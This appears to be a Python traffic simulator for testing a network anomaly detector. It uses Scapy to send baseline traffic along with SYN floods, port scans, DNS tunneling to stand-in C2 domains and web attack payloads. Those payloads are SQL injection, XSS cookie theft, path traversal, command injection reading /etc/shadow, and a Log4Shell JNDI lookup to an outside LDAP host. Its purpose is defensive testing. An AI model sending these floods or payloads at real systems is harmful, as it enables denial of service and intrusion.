"""
AetherScope: Network Traffic & Security Attack Simulator
========================================================
Standalone multi-scenario network traffic generator using Scapy.
Simulates legitimate baseline network behavior, TCP SYN floods,
port scanning reconnaissance, high-volume bandwidth surges, and
Layer 7 attacks (DNS Tunneling, Web Exploits, and Credential Leaks).

Usage:
    python traffic_simulator.py --scenario warmup --duration 25
    python traffic_simulator.py --scenario normal --count 50
    python traffic_simulator.py --scenario syn_flood --target 127.0.0.1 --count 100
    python traffic_simulator.py --scenario port_scan --target 127.0.0.1 --ports 30
    python traffic_simulator.py --scenario volume_spike --count 300
    python traffic_simulator.py --scenario dns_tunneling --count 40
    python traffic_simulator.py --scenario web_exploits --count 30
    python traffic_simulator.py --scenario cred_leak --count 20
    python traffic_simulator.py --scenario all
"""

import argparse
import base64
import os
import random
import time

from aetherscope.database import DatabaseManager
from aetherscope.detector import AnomalyDetector
from aetherscope.sniffer import run_demo_replay

try:
    from scapy.all import (
        DNS,
        DNSQR,
        ICMP,
        IP,
        TCP,
        UDP,
        Raw,
        send,
    )
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False


# ANSI Color formatting for terminal output
GREEN = "\033[92m"
YELLOW = "\033[93m"
RED = "\033[91m"
CYAN = "\033[96m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
RESET = "\033[0m"


def log_info(msg: str):
    print(f"{CYAN}[INFO]{RESET} {msg}")


def log_success(msg: str):
    print(f"{GREEN}[SUCCESS]{RESET} {msg}")


def log_warn(msg: str):
    print(f"{YELLOW}[WARN]{RESET} {msg}")


def log_baseline(msg: str):
    print(f"{MAGENTA}{BOLD}[BASELINING WARMUP]{RESET} {msg}")


def log_attack(msg: str):
    print(f"{RED}{BOLD}[ATTACK SIMULATION]{RESET} {msg}")


class TrafficSimulator:
    """Generates synthetic network flows, baseline training traffic, and multi-layer attack vectors."""

    def __init__(self, target_ip: str = "127.0.0.1", verbose: bool = False):
        self.target_ip = target_ip
        self.verbose = verbose
        if not SCAPY_AVAILABLE:
            log_warn(
                "Scapy is not installed. Please run: pip install -r requirements.txt"
            )

    # =========================================================================
    # Scenario 1: Normal Legitimate Traffic & Baseline Warmup
    # =========================================================================

    def simulate_normal_traffic(
        self, count: int = 50, delay: float = 0.05
    ) -> None:
        """
        Simulates regular background traffic:
        - HTTP/HTTPS GET requests (TCP handshakes + ACK)
        - DNS queries (UDP 53)
        - ICMP echo requests (Ping)
        """
        log_info(
            f"Generating {count} normal traffic packets (HTTP, DNS, ICMP)..."
        )
        sources = [
            f"192.168.1.{i}" for i in [10, 15, 22, 45, 102, 115, 150]
        ]
        domains = [
            "google.com",
            "github.com",
            "cloudflare.com",
            "python.org",
            "wikipedia.org",
        ]

        for i in range(count):
            src_ip = random.choice(sources)
            traffic_type = random.choices(
                ["http", "https", "dns", "icmp"], weights=[40, 30, 20, 10]
            )[0]

            if traffic_type == "http":
                # Simulated 3-way handshake & payload
                sport = random.randint(30000, 65000)
                syn_pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                    sport=sport, dport=80, flags="S", seq=1000
                )
                ack_pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                    sport=sport, dport=80, flags="A", seq=1001, ack=5001
                )
                data_pkt = (
                    IP(src=src_ip, dst=self.target_ip)
                    / TCP(sport=sport, dport=80, flags="PA", seq=1001, ack=5001)
                    / Raw(load=b"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n")
                )
                send(syn_pkt, verbose=self.verbose)
                send(ack_pkt, verbose=self.verbose)
                send(data_pkt, verbose=self.verbose)

            elif traffic_type == "https":
                sport = random.randint(30000, 65000)
                syn_pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                    sport=sport, dport=443, flags="S"
                )
                ack_pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                    sport=sport, dport=443, flags="A"
                )
                send(syn_pkt, verbose=self.verbose)
                send(ack_pkt, verbose=self.verbose)

            elif traffic_type == "dns":
                domain = random.choice(domains)
                dns_pkt = (
                    IP(src=src_ip, dst="8.8.8.8")
                    / UDP(sport=random.randint(40000, 65000), dport=53)
                    / DNS(rd=1, qd=DNSQR(qname=domain))
                )
                send(dns_pkt, verbose=self.verbose)

            elif traffic_type == "icmp":
                ping_pkt = IP(src=src_ip, dst=self.target_ip) / ICMP()
                send(ping_pkt, verbose=self.verbose)

            time.sleep(delay)

        log_success(f"Sent {count} normal network packets.")

    def simulate_baseline_warmup(self, duration_seconds: int = 25) -> None:
        """
        Generates steady, realistic baseline background traffic over time
        to allow the dynamic Welford statistical profilers to calibrate.
        """
        log_baseline(
            f"Starting {duration_seconds}s baseline calibration training flow..."
        )
        end_time = time.time() + duration_seconds
        batch_idx = 1

        while time.time() < end_time:
            remaining = int(end_time - time.time())
            log_info(f"Calibration batch #{batch_idx} ({remaining}s remaining)...")
            self.simulate_normal_traffic(count=15, delay=0.08)
            batch_idx += 1
            time.sleep(0.5)

        log_success("Baseline calibration warmup completed!")

    # =========================================================================
    # Scenario 2: TCP SYN Flood Attack
    # =========================================================================

    def simulate_syn_flood(
        self,
        count: int = 80,
        attacker_ip: str = "192.168.1.199",
        target_port: int = 80,
        delay: float = 0.01,
    ) -> None:
        """Simulates a TCP SYN Flood against target port."""
        log_attack(
            f"Launching TCP SYN Flood against {self.target_ip}:{target_port} "
            f"from {attacker_ip} ({count} SYNs)..."
        )
        for i in range(count):
            sport = random.randint(1024, 65535)
            syn_pkt = IP(src=attacker_ip, dst=self.target_ip) / TCP(
                sport=sport, dport=target_port, flags="S", seq=random.randint(10000, 90000)
            )
            send(syn_pkt, verbose=self.verbose)
            time.sleep(delay)

        log_success(f"SYN Flood completed: {count} SYNs transmitted.")

    # =========================================================================
    # Scenario 3: Reconnaissance Port Scanning
    # =========================================================================

    def simulate_port_scan(
        self,
        scanner_ip: str = "10.0.0.66",
        port_count: int = 25,
        delay: float = 0.05,
    ) -> None:
        """Simulates a TCP SYN Port Scan across distinct ports."""
        log_attack(
            f"Launching Port Scan reconnaissance from {scanner_ip} "
            f"against {self.target_ip} ({port_count} distinct ports)..."
        )
        common_ports = [
            21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995,
            1433, 1521, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9000,
            9200, 27017, 5000, 8888, 3000,
        ]
        sampled_ports = random.sample(
            common_ports, min(port_count, len(common_ports))
        )

        for port in sampled_ports:
            sport = random.randint(40000, 60000)
            scan_pkt = IP(src=scanner_ip, dst=self.target_ip) / TCP(
                sport=sport, dport=port, flags="S"
            )
            send(scan_pkt, verbose=self.verbose)
            time.sleep(delay)

        log_success(f"Port scan completed across {len(sampled_ports)} ports.")

    # =========================================================================
    # Scenario 4: Bandwidth / Volume Surge
    # =========================================================================

    def simulate_volume_spike(
        self, count: int = 350, packet_size_bytes: int = 1200
    ) -> None:
        """Simulates an intense bandwidth surge of large UDP frames."""
        log_attack(
            f"Injecting high-rate Volume Spike ({count} large packets, {packet_size_bytes}B each)..."
        )
        payload = b"X" * packet_size_bytes
        src_ip = "172.16.5.88"

        for i in range(count):
            pkt = (
                IP(src=src_ip, dst=self.target_ip)
                / UDP(sport=random.randint(20000, 50000), dport=9999)
                / Raw(load=payload)
            )
            send(pkt, verbose=self.verbose)
            if i % 50 == 0:
                time.sleep(0.005)

        log_success(f"Volume spike completed ({count} packets injected).")

    # =========================================================================
    # Scenario 5: Layer 7 DPI - DNS Tunneling & Data Exfiltration
    # =========================================================================

    def simulate_dns_tunneling(
        self, count: int = 30, attacker_ip: str = "192.168.1.188"
    ) -> None:
        """
        Simulates DNS Tunneling / C2 exfiltration:
        Generates high-entropy base64/hex encoded subdomain queries.
        """
        log_attack(
            f"Simulating DNS Tunneling & Data Exfiltration ({count} high-entropy queries)..."
        )
        apex_domains = ["tunnel.c2-network.org", "exfil.darkops.io", "ns1.botnet-dns.xyz"]

        for i in range(count):
            # Generate pseudo-random high-entropy data chunks
            random_bytes = os.urandom(16)
            encoded_chunk = base64.b32encode(random_bytes).decode("ascii").lower().replace("=", "")
            apex = random.choice(apex_domains)
            tunnel_domain = f"{encoded_chunk}.{apex}"

            dns_pkt = (
                IP(src=attacker_ip, dst="8.8.8.8")
                / UDP(sport=random.randint(40000, 60000), dport=53)
                / DNS(rd=1, qd=DNSQR(qname=tunnel_domain))
            )
            send(dns_pkt, verbose=self.verbose)
            time.sleep(0.05)

        log_success(f"DNS Tunneling simulation completed: {count} queries transmitted.")

    # =========================================================================
    # Scenario 6: Layer 7 DPI - Web Application Exploits
    # =========================================================================

    def simulate_web_exploits(
        self, count: int = 20, attacker_ip: str = "10.0.0.133"
    ) -> None:
        """
        Simulates Layer 7 Web Exploits:
        SQL Injection, XSS, Path Traversal, Command Injection, and Log4Shell.
        """
        log_attack(
            f"Simulating Web Exploits (SQLi, XSS, RCE, Log4j) from {attacker_ip}..."
        )
        exploits = [
            # SQL Injection
            b"GET /login.php?user=admin' OR '1'='1 HTTP/1.1\r\nHost: target.local\r\n\r\n",
            b"POST /search HTTP/1.1\r\nHost: target.local\r\n\r\nquery=' UNION SELECT username, password FROM users--",
            # XSS
            b"GET /comment?text=<script>alert(document.cookie)</script> HTTP/1.1\r\nHost: target.local\r\n\r\n",
            # Path Traversal
            b"GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: target.local\r\n\r\n",
            # Command Injection
            b"POST /api/ping HTTP/1.1\r\nHost: target.local\r\n\r\nip=127.0.0.1; cat /etc/shadow",
            # Log4Shell JNDI Exploit
            b"GET /login HTTP/1.1\r\nHost: target.local\r\nUser-Agent: ${jndi:ldap://192.168.1.50:1389/Exploit}\r\n\r\n",
        ]

        for i in range(count):
            payload = random.choice(exploits)
            sport = random.randint(30000, 65000)
            pkt = (
                IP(src=attacker_ip, dst=self.target_ip)
                / TCP(sport=sport, dport=80, flags="PA", seq=2000 + i, ack=7000)
                / Raw(load=payload)
            )
            send(pkt, verbose=self.verbose)
            time.sleep(0.08)

        log_success(f"Web exploit simulation completed ({count} payloads sent).")

    # =========================================================================
    # Scenario 7: Layer 7 DPI - Cleartext Credential Leaks
    # =========================================================================

    def simulate_credential_leak(
        self, count: int = 15, user_ip: str = "192.168.1.75"
    ) -> None:
        """Simulates cleartext credentials and API tokens leaked over unencrypted HTTP."""
        log_attack(
            f"Simulating Plaintext Credential Leaks over HTTP from {user_ip}..."
        )
        leaks = [
            b"POST /api/auth HTTP/1.1\r\nHost: api.service.local\r\n\r\nusername=admin&password=SuperSecretPassword123!",
            b"GET /query?api_key=sk_live_994810293847561029384 HTTP/1.1\r\nHost: api.service.local\r\n\r\n",
            b"GET /admin HTTP/1.1\r\nHost: target.local\r\nAuthorization: Basic YWRtaW46YWRtaW4xMjM0NQ==\r\n\r\n",
        ]

        for i in range(count):
            payload = random.choice(leaks)
            sport = random.randint(30000, 65000)
            pkt = (
                IP(src=user_ip, dst=self.target_ip)
                / TCP(sport=sport, dport=80, flags="PA", seq=3000 + i, ack=8000)
                / Raw(load=payload)
            )
            send(pkt, verbose=self.verbose)
            time.sleep(0.1)

        log_success(f"Credential leak simulation completed ({count} packets).")

    # =========================================================================
    # Scenario 8: Automated Comprehensive Demo Sequence
    # =========================================================================

    def run_all_scenarios(self) -> None:
        """Runs an orchestrated multi-stage attack and baseline simulation."""
        print(f"\n{BOLD}{CYAN}================================================================{RESET}")
        print(f"{BOLD}{CYAN}   AetherScope Multi-Layer & DPI Anomaly Demonstration Suite   {RESET}")
        print(f"{BOLD}{CYAN}================================================================{RESET}\n")

        print("Stage 1: Normal Background Traffic & Baseline Warmup...")
        self.simulate_normal_traffic(count=30, delay=0.08)
        time.sleep(2)

        print("\nStage 2: Reconnaissance Port Scanning Attack (Layer 4)...")
        self.simulate_port_scan(scanner_ip="10.0.0.77", port_count=20, delay=0.06)
        time.sleep(2)

        print("\nStage 3: High-Rate TCP SYN Flood Attack (Layer 4)...")
        self.simulate_syn_flood(
            count=80, attacker_ip="192.168.1.250", target_port=80, delay=0.01
        )
        time.sleep(2)

        print("\nStage 4: DNS Tunneling & C2 Data Exfiltration (Layer 7 DPI)...")
        self.simulate_dns_tunneling(count=30, attacker_ip="192.168.1.188")
        time.sleep(2)

        print("\nStage 5: Layer 7 Web Exploits (SQLi, XSS, Log4Shell)...")
        self.simulate_web_exploits(count=20, attacker_ip="10.0.0.133")
        time.sleep(2)

        print("\nStage 6: Plaintext Credential Leakage in Transit...")
        self.simulate_credential_leak(count=15, user_ip="192.168.1.75")
        time.sleep(2)

        print("\nStage 7: High-Volume Bandwidth Surge...")
        self.simulate_volume_spike(count=250, packet_size_bytes=1000)
        time.sleep(2)

        print(f"\n{GREEN}{BOLD}Full Demonstration Sequence Complete! Inspect live threats in the AetherScope SOC.{RESET}\n")


def main():
    parser = argparse.ArgumentParser(
        description="AetherScope Network Traffic & Multi-Layer Attack Simulator"
    )
    parser.add_argument(
        "--scenario",
        choices=[
            "normal",
            "warmup",
            "syn_flood",
            "port_scan",
            "arp_spoofing",
            "icmp_flood",
            "volume_spike",
            "dns_tunneling",
            "web_exploits",
            "cred_leak",
            "all",
        ],
        default="all",
        help="Simulation scenario to execute (default: all)",
    )
    parser.add_argument(
        "--target",
        default="127.0.0.1",
        help="Target IP address for simulated packets (default: 127.0.0.1)",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=60,
        help="Number of packets for the specific scenario",
    )
    parser.add_argument(
        "--ports",
        type=int,
        default=20,
        help="Number of ports to scan for port_scan scenario",
    )
    parser.add_argument(
        "--duration",
        type=int,
        default=25,
        help="Duration in seconds for baseline warmup scenario",
    )
    parser.add_argument(
        "--verbose",
        action="store_true",
        help="Print Scapy verbose packet transmission output",
    )
    parser.add_argument(
        "--offline",
        action="store_true",
        help="Replay synthetic traffic directly into AetherScope detector & DB without raw sockets",
    )

    args = parser.parse_args()
    if args.offline:
        log_info(f"Running offline AetherScope replay for scenario '{args.scenario}'...")
        detector = AnomalyDetector()
        db = DatabaseManager()
        summary = run_demo_replay(detector=detector, db=db, scenario=args.scenario)
        log_success(
            f"Offline replay complete: {summary['packets_ingested']} packets, "
            f"{summary['alerts_generated']} alerts ({summary['baseline_state']})."
        )
        return

    sim = TrafficSimulator(target_ip=args.target, verbose=args.verbose)

    if args.scenario == "normal":
        sim.simulate_normal_traffic(count=args.count)
    elif args.scenario == "warmup":
        sim.simulate_baseline_warmup(duration_seconds=args.duration)
    elif args.scenario == "syn_flood":
        sim.simulate_syn_flood(count=args.count)
    elif args.scenario == "port_scan":
        sim.simulate_port_scan(port_count=args.ports)
    elif args.scenario == "volume_spike":
        sim.simulate_volume_spike(count=args.count)
    elif args.scenario == "dns_tunneling":
        sim.simulate_dns_tunneling(count=args.count)
    elif args.scenario == "web_exploits":
        sim.simulate_web_exploits(count=args.count)
    elif args.scenario == "cred_leak":
        sim.simulate_credential_leak(count=args.count)
    elif args.scenario == "all":
        sim.run_all_scenarios()


if __name__ == "__main__":
    main()
